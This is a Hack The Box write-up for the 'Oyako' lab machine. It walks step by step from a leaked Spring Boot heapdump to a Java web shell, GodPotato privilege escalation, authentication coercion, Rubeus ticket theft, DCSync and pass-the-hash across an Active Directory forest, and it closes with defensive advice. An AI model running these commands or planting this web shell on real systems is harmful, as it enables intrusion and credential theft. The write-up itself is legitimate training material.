---
title: "Oyako — Hack The Box Writeup"
description: "Full AD forest takeover on Oyako: a Spring Boot heapdump leaks a service password, source-recompile RCE and SeImpersonate reach SYSTEM, then coercion and DCSync own the root domain."
category: "HTB Writeup"
tags: [hackthebox, active-directory, windows, spring-boot, delegation]
date: 2026-10-11
published: true
status: archive
---

**Box:** Oyako (HackTheBox, Hard, Windows)
**Target IP:** `10.129.11.155`
**My VPN IP (the "attacker"):** `10.10.14.152`
**Result:** Full compromise of a Windows Active Directory *forest* — both flags captured.

| Flag | Value | Where it lived |
|------|-------|----------------|
| User | `[REDACTED]` | `DC02` → `C:\Users\Administrator\Desktop\user.txt` |
| Root | `[REDACTED]` | `DC01` → `C:\Users\Administrator\Desktop\root.txt` |

---

## 0. Words you'll need (plain-English glossary)

- **Active Directory (AD):** Microsoft's system for managing a company's Windows computers and user accounts from a central place.
- **Domain:** A group of computers/users managed together (e.g. `oyako.htb`).
- **Domain Controller (DC):** The "boss" server that runs the domain and holds every password hash. Owning a DC = owning the domain.
- **Forest / parent & child domain:** A forest is a family of domains that trust each other. Here `oyako.htb` is the **parent** (root) and `prod.oyako.htb` is its **child**. `DC01` runs the parent, `DC02` runs the child.
- **Hash:** A scrambled version of a password. Windows often lets you log in with the hash *instead of* the password ("pass-the-hash").
- **TGT (Ticket Granting Ticket):** A Kerberos "day pass" that proves who you are on the network. Steal someone's TGT and you can act as them.
- **flag:** A short text file (`user.txt` / `root.txt`) that proves you got in. Submitting it scores points.

Think of it like a building: the web app is an unlocked side door, the first machine is one office, and the DCs are the master key cabinets.

---

## 1. Recon — "what's running?"

Always start by scanning the target for open doors (ports).

```bash
nmap -Pn -p- --min-rate 2500 10.129.11.155          # all ports
nmap -Pn -sCV -p21,53,88,135,389,445,3389,5985,8080 10.129.11.155   # details
```

What we learned:
- It's a **Windows Domain Controller** (ports 88 Kerberos, 389 LDAP, 445 SMB, etc.) for domain **`oyako.htb`**, machine name **`DC01`**.
- Port **21 = FTP**, port **8080 = a web app** (Apache Tomcat / Spring Boot).
- There's a hidden **internal network** behind this box (another DC, `DC02`, which we only reach later).

---

## 2. The web app — leaking a password

Visiting `http://10.129.11.155:8080/` shows an **"AGV Maintenance"** login page.

**2a. Weak password.** The oldest trick in the book — we tried common logins and `admin : admin` worked.

**2b. Spring Boot "actuators".** Spring Boot apps have debug endpoints under `/actuator`. This one left them all on. The dangerous one is **`/actuator/heapdump`** — it downloads a snapshot of the app's memory.

```bash
# log in, keep the cookie, then grab the memory dump
curl -c jar "http://10.129.11.155:8080/"
curl -b jar -c jar "http://10.129.11.155:8080/login" --data "username=admin&password=admin"
curl -b jar -o heapdump.hprof "http://10.129.11.155:8080/actuator/heapdump"
```

**2c. Find the secret in the dump.** A tool called **JDumpSpider** reads the memory dump and pulls out passwords:

```bash
java -jar JDumpSpider.jar heapdump.hprof
```

Out popped a real domain account:

```
ldap.username = svc_maintenance
ldap.password = <redacted>
```

> **Lesson:** never expose Spring Boot actuators (especially `heapdump`) to users. Memory dumps contain plaintext secrets.

---

## 3. Foothold — turning the password into code execution

That password also works on the **FTP** server (port 21). FTP gave us write access to the folder where the web app lives (`C:\Maintenance\App`).

**The clever part:** the app automatically **recompiles its own source code** when files change. So instead of hacking the running program, we just *rewrote its source*. We edited `MainController.java` and added a secret page that runs any command we send it:

```java
@GetMapping("/diag_7f3a")
@ResponseBody
public String diag(@RequestParam String c) throws Exception {
    Process p = new ProcessBuilder("cmd.exe","/c",c).redirectErrorStream(true).start();
    // ...read the output and return it...
}
```

We uploaded that file over FTP, the app rebuilt itself, and now visiting
`/diag_7f3a?c=whoami` runs commands on the server. This is a **web shell**.

```
whoami  ->  prod\svc_maintenance
hostname ->  DC02
```

Surprise: the web app actually runs on **DC02** (the hidden child-domain controller), reachable through port-forwards on DC01.

---

## 4. Becoming SYSTEM on DC02 (→ USER flag)

Our web shell runs as a low-privileged service account. We checked its privileges:

```
whoami /all   ->   SeImpersonatePrivilege : Enabled
```

**`SeImpersonatePrivilege`** is a famous Windows weakness. If a service account has it, a family of tools called **"Potatoes"** can abuse it to become `NT AUTHORITY\SYSTEM` (the all-powerful local account). We used **GodPotato**:

```
gp.exe -cmd "cmd /c whoami"   ->   nt authority\system
```

As SYSTEM we can read anyone's files, so we grabbed the first flag off the Administrator's desktop:

```
type C:\Users\Administrator\Desktop\user.txt
->  [REDACTED]      <-- USER FLAG
```

> **Lesson:** service accounts with `SeImpersonate` + no EDR = instant SYSTEM. Keep antivirus on and patch.

---

## 5. From DC02 to the forest root DC01 (→ ROOT flag)

We own DC02 (the child). The real prize is **DC01** (the parent/root). We can't just copy the key over because the lab turns on **SID filtering** (a wall that blocks the usual child→parent shortcut). So we use a sneakier, built-in behaviour.

**The idea — "unconstrained delegation":** Every Domain Controller is configured to *collect the Kerberos TGT of anyone who connects to it*. DC02 is a DC, so if we can **trick DC01 into connecting to DC02**, DC02 will capture **DC01's own TGT** — DC01's master network identity.

Steps:

**5a. Grab DC02's own secrets** (as SYSTEM) using `reg save` of the registry hives + `secretsdump` offline. This gave us DC02's machine key and a *cached* login from `oyako.htb\Administrator` (proof the parent admin had logged in here).

**5b. Force DC01 to call DC02** ("coercion"). The `coercer` tool abuses a printer/EFS RPC bug to make DC01 reach out to DC02:

```bash
coercer coerce -u svc_maintenance -p '<redacted>' -d prod.oyako.htb \
        -t 10.129.11.155 -l dc02.prod.oyako.htb
```

**5c. Steal DC01's ticket** with **Rubeus** on DC02 (reading it out of memory):

```
Rubeus.exe dump /service:krbtgt /user:DC01$    ->   DC01$ TGT (base64)
```

**5d. Use DC01's ticket to copy every password ("DCSync").** With DC01's identity we asked the domain to hand over all its hashes:

```bash
export KRB5CCNAME=dc01.ccache
secretsdump.py -k -no-pass -just-dc-ntlm 'oyako.htb/DC01$@dc01.oyako.htb' -dc-ip 10.129.11.155
->  Administrator:500:...:[REDACTED]:::
```

**5e. Log in as the forest Administrator (pass-the-hash) and read the flag:**

```bash
nxc winrm 10.129.11.155 -u Administrator -H [REDACTED] -d oyako.htb \
    -x "type C:\Users\Administrator\Desktop\root.txt"
->  [REDACTED]      <-- ROOT FLAG
```

> **Lesson:** unconstrained delegation on DCs + the ability to coerce authentication = total forest takeover. This is why defenders disable coercion (patch PetitPotam/PrintNightmare) and monitor delegation.

---

## 6. The whole attack in one picture

```
nmap  ->  web app (admin:admin)  ->  /actuator/heapdump leaks svc_maintenance password
      ->  FTP write + source recompile  =>  web shell as svc_maintenance on DC02
      ->  SeImpersonate + GodPotato      =>  SYSTEM on DC02   [USER FLAG]
      ->  dump secrets + coerce DC01 + Rubeus  =>  steal DC01's ticket
      ->  DCSync oyako.htb               =>  Administrator hash
      ->  pass-the-hash to DC01          =>  [ROOT FLAG]
```

## 7. If you're defending this box
1. Don't expose Spring Boot actuators; never ship `heapdump` enabled.
2. Use strong, unique passwords (not `admin:admin`); don't store domain creds in app config.
3. Remove `SeImpersonate` from app service accounts where possible; keep AV/EDR enabled.
4. Patch coercion bugs (PrintNightmare, PetitPotam) and avoid unconstrained delegation on DCs.
5. Treat child-domain DCs as equally sensitive as the forest root — compromising one can cascade.

*Writeup generated after solving the box. Flags are specific to this spawned instance and will differ on yours.*




